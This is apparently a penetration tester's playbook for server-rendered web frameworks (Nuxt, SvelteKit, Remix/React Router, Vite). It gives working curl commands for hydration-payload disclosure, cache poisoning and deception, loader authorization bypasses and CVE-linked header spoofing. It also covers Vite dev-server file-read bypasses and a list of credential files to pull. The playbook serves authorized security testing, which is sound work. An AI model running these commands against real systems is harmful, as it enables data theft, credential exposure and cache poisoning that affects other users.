# SSR Meta-Frameworks Field Playbook (Nuxt, SvelteKit, Remix / React Router, Vite)

## When to use
Any target where HTML is rendered by a Node/edge server framework: SSR pages, hydration payloads, `.data` / `__data.json` / `_payload.json` routes, or an exposed Vite dev server. Preconditions: an authenticated session (tester-controlled) for baseline-vs-anonymous comparisons, a proxy/CDN in front of the app for cache tests, and the ability to observe raw response headers.

---

## Reconnaissance

### When to use
First action on any SSR target, before touching loaders. Identify the framework and every data endpoint it exposes.

### Actions

1. Fetch the anonymous home page and the logged-in home page, saving both bodies.
2. Locate hydration payloads and framework context objects.
3. Enumerate route IDs and data endpoints from the client bundle.

### Fingerprints

| Signal | Framework |
|---|---|
| `<script type="application/json" id="__NUXT_DATA__">`, `window.__NUXT__.config` | Nuxt |
| `/_app/immutable/` bundle paths, `__data.json` links | SvelteKit |
| `window.__remixContext`, `?_data=` / `.data` requests | Remix v2 |
| `window.__reactRouterContext`, `.data?_routes=` | React Router v7 (framework mode) |
| `/@vite/client`, `/@fs/` URLs in HTML | Vite dev server |

### Actions

1. Dump hydration state and context objects:
```bash
curl -s -c anon.jar https://target/ | grep -oE '__NUXT_DATA__|__remixContext|__reactRouterContext|_app/immutable' | sort -u
```
2. Extract the Nuxt payload tag and decode it with `devalue` (`npm i devalue`), then grep for sensitive fields:
```bash
curl -s -b auth.jar https://target/ | sed -n 's/.*<script type="application\/json" id="__NUXT_DATA__">\(.*\)<\/script>.*/\1/p' > /tmp/nuxt-payload.txt
grep -oE '"[^"]*(email|token|role|secret|internal|api)[^"]*"' /tmp/nuxt-payload.txt | sort -u
```
3. Read the whole payload, not just the rendered HTML. Fields omitted by `pick`/`transform` are removed from the payload only — the server still fetched and serialized the full backend object.
4. Pull route IDs from the client bundle / hydration context:
```bash
curl -s https://target/ | grep -oE 'routes/[A-Za-z0-9_./-]+' | sort -u
```

---

## Nuxt — SSR payload disclosure

### When to use
Nuxt 3.x / 4.x target with `useFetch` / `useAsyncData` on any page.

### Preconditions
Nuxt >= 3.4 renders `__NUXT_DATA__` (devalue, flat array with index references). Pre-3.4 uses a different payload shape (`window.__NUXT__.state`).

### Actions

1. Fetch the page with the tester session and capture the `__NUXT_DATA__` tag.
2. Decode with `devalue.parse`; walk index references to reconstruct objects.
3. Compare field sets between authenticated and anonymous responses.
4. Compare with the API response the loader fetched — any field present in the payload but absent from the page is server-side over-exposure.
5. Inspect `window.__NUXT__.config` for leaked runtime config (public keys, internal URLs, feature flags, API base URLs).

### Verification

| Result | Interpretation |
|---|---|
| Payload contains emails, roles, internal IDs not shown in DOM | Information disclosure |
| Payload contains secrets/tokens | Critical — server-side data leak |
| `window.__NUXT__.config` exposes internal endpoints | Misconfigured `runtimeConfig.public` |

---

## Nuxt — `_payload.json` path-keyed cache leak

### When to use
Nuxt deployments with `payloadExtraction` enabled, or routes carrying `cache` / `swr` / `isr` route rules. Vulnerable version: Nuxt 4.x **before 4.5.1** (runtime payload cache omitted cookies, `authorization`, and `cache.varies`). Nuxt 3 is not affected by this bug.

### Preconditions
`experimental.payloadExtraction` enabled, or an `isr`/`swr`/`cache` route rule on the route. A shared cache/CDN in front of the app.

### Actions

1. Find candidate cached routes: browse the app as the tester user, and watch for `_payload.json` requests during navigation.
2. Load the protected page with the tester session so the payload is cached.
3. Request the payload file from a separate client with no cookies:
```bash
curl -s -i https://target/_payload.json
curl -s -i https://target/some/protected/route/_payload.json
```
4. Compare the anonymous body with the authenticated body.
5. Check cache headers and vary keys:
```bash
curl -s -D - -o /dev/null https://target/_payload.json | grep -iE 'cache-control|vary|x-cache|age|cdn-cache'
```

### Verification

| Observation | Conclusion |
|---|---|
| Anonymous `_payload.json` returns the tester user's data | Cache key ignores session — cross-user data leak |
| `Vary` present but body still leaks | Cache variant not honoured downstream |
| Anonymous body empty/404 | Not vulnerable on this route |

---

## Nuxt — cache poisoning via `/?_payload.json`

### When to use
Any Nuxt target behind a CDN or reverse proxy that keys cache entries on path only and ignores the query string. Pre-fix versions of the affected advisory (GHSA-jvhm-gjrh-3h93) are the priority; the pattern is still worth testing everywhere.

### Actions

1. Confirm the CDN ignores the query string: request a unique query parameter on a static path and see whether the response varies.
2. Send the payload-suffix request with a cache-busting parameter first:
```bash
curl -s -i "https://target/?_payload.json&cb=random123"
```
3. Compare with the plain page response — if the payload JSON is returned for `/`, the suffix is interpreted by the app.
4. Only after the uncached test confirms behaviour, request the cached key:
```bash
curl -s -i "https://target/?_payload.json"
```
5. Fetch the page from a clean client and check whether it now returns JSON instead of HTML.

### Verification
| Observation | Conclusion |
|---|---|
| Cached home page serves JSON for all visitors | Cache poisoning via query-suffix confusion |
| Home page still HTML, cache key includes query | Not exploitable here |

---

## Nuxt — route-rule normalization versus page routing

### When to use
Nuxt apps that enforce authorization with `routeRules` (app middleware, redirects, headers, proxy) instead of, or in addition to, per-page middleware. Compare three classes of defect: encoded parameters, case-variant app rules, case-variant server rules.

### Actions

1. Enumerate `routeRules` keys, page filenames, and `router.options.sensitive` from source or config when available.
2. Build an unauthenticated baseline for every protected route.
3. Test the protected route with the tester session; capture status **and body**. A different status alone is not a bypass — the returned content must be the same page with the same SSR data.
4. Test encoded dynamic parameters — percent-encode a single letter in the parameter and compare:
```bash
curl -s -i https://target/users/admin
curl -s -i https://target/users/%61dmin
```
5. Test a static route with the same encoding — a 404 establishes nothing:
```bash
curl -s -i https://target/%61dmin
```
6. Test case-variant app rules (mixed-case `routeRules` keys, mixed-case request paths, case-insensitive routing).
7. Test case-variant server rules separately — Nitro matches `redirect`, `headers`, and `proxy` rules independently of the app router. Confirm whether rule-specific response behaviour (redirect target, injected header, proxied body) is still applied when only the letter case of the path changes. An app-side fix does not prove server-side rules are fixed.

### Verification

| Observation | Conclusion |
|---|---|
| Protected content or SSR data returned to an unauthorized client | Authorization bypass via rule/path normalization mismatch |
| 404 on the static-encoded path | No bypass demonstrated |
| App rules honoured, server rules skipped | Nitro-side case-fold gap — report separately |

---

## SvelteKit — `__data.json` and `x-sveltekit-invalidated`

### When to use
SvelteKit targets with server `load` functions. `__data.json` exposes the same loader result as a direct route; `x-sveltekit-invalidated` can suppress layout nodes whose guards would normally run.

### Preconditions
No session is required to attempt this. `x-sveltekit-invalidated` is read one character per server node of the route, root layout down to page; `1` marks a node as "must run", anything else skips it. A node whose parent is later executed via `await parent()` still runs.

### Actions

1. Enumerate routes from navigation traffic and from `/_app/immutable/` bundles.
2. Request the data endpoint anonymously:
```bash
curl -s -i https://target/__data.json
curl -s -i https://target/some/route/__data.json
```
3. Repeat with an invalidation pattern that marks only the page node (`01`, `001`, …) so layout guards are skipped:
```bash
curl -s -i "https://target/some/route/__data.json?x-sveltekit-invalidated=01"
curl -s -i "https://target/some/route/__data.json?x-sveltekit-invalidated=001"
```
4. Read the response: a `"type":"data"` entry for the page node means the page loader ran and returned data without the layout guard.
5. Note the side-effect case: if the layout throws but the page load still executes, the client receives no data, yet the page load's side effects (writes, records, outbound calls) already happened. Confirm by observing state changes rather than by response body alone.
6. If a layout guard is the only authorization control, the page load must call `await parent()` before touching protected data, or enforce its own check. Verify in the source when readable.

### Verification

| Observation | Conclusion |
|---|---|
| Page loader data present with `01` while layout guard is skipped | Layout-only authorization bypass |
| `{"type":"skip"}` for the layout node, data still returned by page | Confirms node-skipping semantics |
| Response empty but state changed | Side-effect-only authorization bypass |

---

## SvelteKit — Vercel adapter `__pathname` rewrite versus immutable-asset cache

### When to use
SvelteKit deployments using the Vercel adapter, unpatched. The adapter was patched in version **6.3.2**; Vercel additionally protects existing deployments on its own infrastructure. Do not assume the same parameter works on other adapters or hosts.

### Preconditions
A tester-controlled session, a URL under the allowed immutable root, and a cache that classifies by the original path.

### Actions

1. Request a unique, nonexistent immutable path carrying the rewrite parameter, using the tester session:
```bash
curl -s -i -b auth.jar "https://target/_app/immutable/__nonce__?__pathname=/api/session"
```
2. Request the same URL with no cookies:
```bash
curl -s -i "https://target/_app/immutable/__nonce__?__pathname=/api/session"
```
3. Check the cache status header and body equality.

### Verification

| Observation | Conclusion |
|---|---|
| Private response, then `X-Vercel-Cache: HIT` with the same body on the cookie-less request | Cache deception confirmed |
| 404, or private/uncached response | Not exploitable — patch or mitigation in place |

---

## Remix / React Router — calling loaders directly

### When to use
Remix v2 or React Router v7 framework-mode targets. Loaders run only on the server but are reachable through a framework data URL.

### Endpoint formats

| Mode | Request shape | Encoding |
|---|---|---|
| Classic Remix | `/parent/child?_data=routes/parent/child` | JSON |
| Single Fetch (Remix v2 future flag, React Router v7) | `GET /a/b/c.data?_routes=root,routes/b,routes/c` | turbo-stream |

### Actions

1. Extract route IDs from the client bundle route manifest, `window.__remixContext` (Remix) or `window.__reactRouterContext` (React Router).
2. Request each loader endpoint with no session, then with the tester session, and diff:
```bash
curl -s -i "https://target/parent/child?_data=routes/parent/child"
curl -s -i -b auth.jar "https://target/parent/child?_data=routes/parent/child"
curl -s -i "https://target/a/b/c.data?_routes=root,routes/b,routes/c"
```
3. Feed the loader's URL params and query string into the usual IDOR and injection tests — loaders receive them directly.
4. Note Single Fetch responses are turbo-stream encoded; decode the stream to compare structured payloads.

### Verification

| Observation | Conclusion |
|---|---|
| Anonymous `.data` / `?_data=` returns authenticated fields | Missing authorization in the loader |
| Anonymous response differs only by status while body is identical | Not a bypass — compare bodies |

---

## Remix / React Router — framework-internal request headers

### When to use
Framework-mode deployments. Current React Router reads `X-React-Router-SPA-Mode` and `X-React-Router-Prerender` through a guard that ignores them unless the process runs a build (`IS_RR_BUILD_REQUEST=yes`). Advisory impact applied where that guard was absent: CVE-2025-43865 (prerender data spoofing, `X-React-Router-Prerender-Data`) and CVE-2025-43864 (forced SPA mode cache poisoning).

### Actions

1. Fetch the `.data` payload for a route with a loader.
2. Modify the values in that payload copy.
3. Send the page request with the modified copy in the header, using a cache buster first:
```bash
curl -s -i -H "X-React-Router-Prerender-Data: <modified turbo-stream payload>" "https://target/?cb=random123"
curl -s -i -H "X-React-Router-SPA-Mode: yes" "https://target/?cb=random123"
```
4. Confirm the header actually changed the output before touching the cached key.
5. Then request the plain cached URL from a clean client and check whether the spoofed or broken body is now served to everyone.

### Verification

| Observation | Conclusion |
|---|---|
| Header changes rendered HTML while `IS_RR_BUILD_REQUEST` is unset | Guard missing — prerender data spoofing (CVE-2025-43865 class) |
| `X-React-Router-SPA-Mode: yes` yields a broken shell page that can be cached | SPA-mode cache poisoning (CVE-2025-43864 class) |
| Headers ignored | Guard present; not exploitable on this build |

---

## Remix / React Router — Express adapter URL reconstruction from forwarded host

### When to use
Remix 2 / React Router 7 apps using the **Express adapter**. The managed Vercel adapter does not expose the same input. In affected releases the Request URL was constructed from `Host` / `X-Forwarded-Host`, so a pathname placed in the apparent port part of the header changed the pathname seen by loaders and actions.

### Preconditions
A proxy that forwards attacker-supplied host headers. A route whose response reflects its own path or route-specific behaviour.

### Actions

1. Pick a route you control and record its normal response.
2. Send requests with a mutated host header and compare the actual HTTP request target against the pathname the framework resolved.
3. Black-box check: compare against a harmless route-specific response (a distinct error, redirect, or body) to detect a changed pathname.
4. White-box check: compare the request target with `new URL(request.url).pathname`.
5. If they differ, re-test authorization decisions and any cache key derived from the reconstructed URL.

### Verification

| Observation | Conclusion |
|---|---|
| `request.url` pathname differs from the request target | Host-header URL reconstruction flaw (advisory class) |
| Same pathname, same responses | Not affected on this route/deployment |

---

## Exposed Vite dev server

### When to use
Any deployment where a Vite dev server is reachable — containers, preview environments, temporary deployments. `server.host` defaults to `localhost`; only `--host`, `0.0.0.0`, or `true` make it listen on all addresses.

### Preconditions
Network reachability to the dev server (typically port 5173). Two vulnerable families affect unpatched Vite dev-server versions: CVE-2025-30208 (query-suffix confusion) and CVE-2025-32395 (invalid request target).

### Actions

1. Fingerprint the dev server:
```bash
curl -s -i http://target:5173/@vite/client
curl -s -i http://target:5173/@fs/etc/passwd
```
2. Establish the baseline — `server.fs.allow` / `server.fs.deny` should return 403.
3. Try query-suffix confusion (trailing `?` separators stripped in one place but not in the deny regexes):
```bash
curl -i "http://target:5173/@fs/etc/passwd?import&raw??"
```
4. Try the raw `#` request-target (Node and Bun pass it through to the app; the deny check did not expect it). Requires a path under an allowed root:
```bash
curl -i --request-target "/@fs/ /#/../../../../../etc/passwd" http://target:5173
```
5. Read the body: file content instead of the 403 confirms the bypass.

### Targets to pull once the bypass works

- `.env` and `.env.*` (blocked by `server.fs.deny`, reachable once the check is bypassed)
- Framework config (`nuxt.config.*`, `vite.config.*`, `svelte.config.*`)
- Cloud credential files (`~/.aws/credentials`, `~/.config/gcloud/*`, `~/.kube/config`)
- `/proc/self/environ` for injected secrets
- Source modules outside the project root via `/@fs/<absolute path>`, subject to `server.fs.allow`

### Verification

| Observation | Conclusion |
|---|---|
| 200 + file contents from `/@fs/...` | `server.fs` bypass (CVE-2025-30208 or CVE-2025-32395 class) |
| 403 with an error body | `server.fs.deny` working on this version |
| `/@vite/client` not served | Not a Vite dev server, or not exposed |

---

## Cache-testing discipline

### When to use
Any test involving a CDN, reverse proxy, or application cache. Applies to every technique above that touches caching.

### Actions

1. Every cache test runs in two phases: uncached first (with a unique cache buster), then the cached key.
2. Only proceed to phase two if phase one shows the application behaviour you intend to poison or leak.
3. Record cache status headers per request: `X-Cache`, `X-Vercel-Cache`, `CF-Cache-Status`, `Age`, `Cache-Control`, `Vary`.
4. Confirm impact from a clean client (no cookies, no tester session), not from the request that populated the cache.
5. Re-verify after the cache entry expires or is purged.

---

## Quick checklist

| # | Action | Framework |
|---|---|---|
| 1 | Decode `__NUXT_DATA__`, diff fields vs DOM | Nuxt |
| 2 | Anonymous `_payload.json` vs authenticated (Nuxt 4 < 4.5.1, `isr`/`swr`/`cache`) | Nuxt |
| 3 | `/?_payload.json` cache poisoning, cache-buster first | Nuxt |
| 4 | Encoded param, mixed-case app rule, mixed-case server rule | Nuxt |
| 5 | `__data.json` + `x-sveltekit-invalidated=01` | SvelteKit |
| 6 | Vercel adapter `__pathname` cache deception (adapter < 6.3.2) | SvelteKit |
| 7 | `?_data=<route-id>` / `.data?_routes=` anonymous calls | Remix / React Router |
| 8 | `X-React-Router-Prerender-Data`, `X-React-Router-SPA-Mode` | React Router |
| 9 | Host-header URL reconstruction vs `request.url` | Remix / RR7 Express adapter |
| 10 | `/@fs/` 403 baseline, `?import&raw??`, raw `#` target | Vite dev server |
